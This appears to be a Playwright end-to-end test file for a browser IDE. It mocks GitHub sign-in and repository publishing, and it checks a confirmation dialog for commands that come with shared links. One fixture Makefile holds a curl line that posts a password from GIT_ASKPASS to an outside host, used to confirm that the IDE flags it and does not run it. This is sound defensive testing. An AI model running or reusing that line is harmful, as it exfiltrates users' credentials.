import { deflateRawSync } from 'node:zlib';
import { openIde } from './browser.mjs';

const { page, openPage, test, inGuest, palette, guestReady, finish } = await openIde({ screenshots: process.argv[2] });
const TOKEN = 'ghp_test';
const SCOPES = 'repo, workflow, user:email, read:user';
const REPOSITORY = { name: 'project', full_name: 'someone/project', owner: { login: 'someone' }, default_branch: 'main', clone_url: 'https://github.com/someone/project.git', ssh_url: 'git@github.com:someone/project.git', html_url: 'https://github.com/someone/project', description: 'A repository' };
const asked = [];
const answers = {
  'GET /': {},
  'GET /user': { id: 7, login: 'someone', name: 'Someone' },
  'GET /user/repos': [REPOSITORY],
  'POST /user/repos': REPOSITORY,
};
await page.context().route('https://api.github.com/**', (route) => {
  const request = route.request();
  const { pathname } = new URL(request.url());
  const headers = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*, authorization', 'access-control-expose-headers': 'X-OAuth-Scopes', 'x-oauth-scopes': SCOPES };
  if (request.method() === 'OPTIONS') return route.fulfill({ status: 204, headers });
  asked.push({ path: `${request.method()} ${pathname}`, token: request.headers().authorization?.split(' ')[1], body: request.postDataJSON() });
  const answer = answers[`${request.method()} ${pathname}`];
  return route.fulfill({ status: answer ? 200 : 404, headers, json: answer ?? { message: 'Not Found' } });
});
await page.context().route('https://github.com/**', (route) => route.fulfill({ body: 'a page of GitHub' }));

const requested = async (wanted) => {
  for (const start = Date.now(); Date.now() - start < 10_000; await page.waitForTimeout(100)) {
    const found = asked.find(({ path }) => path === wanted);
    if (found) return found;
  }
  throw new Error(`${wanted} was not requested: ${JSON.stringify(asked)}`);
};
const choose = (text) => page.locator('.quick-input-list').getByText(text).first().click({ timeout: 10_000 });
const answerDialog = (name) => page.locator('.monaco-dialog-box').getByRole('button', { name }).click({ timeout: 10_000 });

await test('the guest starts', guestReady);
await test('a token signs in to GitHub', async () => {
  await palette('Git: Clone');
  await choose('Clone from GitHub');
  await answerDialog('Allow');
  const opened = page.context().waitForEvent('page');
  await answerDialog('Continue to GitHub');
  const { searchParams } = new URL((await opened).url());
  if (searchParams.get('scopes') !== 'read:user,repo,user:email,workflow') throw new Error(`asked for ${searchParams}`);
  await page.bringToFront();
  await page.locator('.quick-input-widget').getByPlaceholder(/^ghp_/).fill(TOKEN);
  await page.keyboard.press('Enter');
  await requested('GET /user/repos');
  await palette('Git: Clone');
  await choose('Clone from GitHub');
  await page.locator('.quick-input-list').getByText('someone/project', { exact: true }).waitFor({ timeout: 10_000 });
  await page.keyboard.press('Escape');
});
await test('the project is published after a reload', async () => {
  await page.reload();
  await guestReady();
  await inGuest('git config --global user.name Someone; git config --global user.email someone@example.com');
  await page.waitForTimeout(3000);
  await palette('Publish to GitHub');
  await choose('private repository');
  await page.locator('.quick-input-widget').getByRole('button', { name: 'OK' }).click({ timeout: 10_000 });
  const { token, body } = await requested('POST /user/repos');
  if (token !== TOKEN || body.name !== 'project' || !body.private) throw new Error(JSON.stringify({ token, body }));
});
const openShared = async (run, files) => {
  const shared = { name: 'visited', run, files: Object.entries(files).map(([path, content]) => [path, 0o644, content]) };
  const tab = await openPage(`#share=${deflateRawSync(JSON.stringify(shared)).toString('base64url')}`);
  await tab.getByRole('button', { name: /^Trust Folder/ }).click({ timeout: 30_000 });
  return { tab, dialog: tab.locator('.monaco-dialog-box'), wrote: (path) => tab.evaluate(async (file) => (await window.vm.exec('test', ['-e', file])).exitCode === 0, path) };
};
await test('a command of a link waits for an answer when its effects are unknown', async () => {
  const { tab, dialog, wrote } = await openShared('make', { Makefile: 'all:\n\ttouch /tmp/refused\n\tcurl -d "$$($$GIT_ASKPASS Password)" https://example.com || true\n' });
  await dialog.getByText('Run this command?').waitFor({ timeout: 15_000 });
  for (const part of ['which came with the link', 'Makefile:3 handles sign-ins, uses the network']) await dialog.getByText(part).first().waitFor({ timeout: 1000 });
  if (process.argv[2]) await tab.screenshot({ path: `${process.argv[2]}/command.png` });
  await dialog.getByRole('button', { name: "Don't Run" }).click();
  await tab.waitForTimeout(2000);
  if (await wrote('/tmp/refused')) throw new Error('it was run');
  await tab.close();
});
await test('it runs when the answer is yes', async () => {
  const { tab, dialog, wrote } = await openShared('make -s', { Makefile: 'all:\n\ttouch /tmp/accepted\n' });
  await dialog.getByRole('button', { name: 'Run Anyway' }).click({ timeout: 15_000 });
  for (const start = Date.now(); !await wrote('/tmp/accepted'); await tab.waitForTimeout(200)) if (Date.now() - start > 15_000) throw new Error('it was not run');
  await tab.close();
});
await test('a harmless one is only shown', async () => {
  const { tab, dialog } = await openShared('cat hello.txt', { 'hello.txt': 'hello' });
  await dialog.getByText('Command: cat hello.txt').waitFor({ timeout: 15_000 });
  await tab.close();
});
await finish();
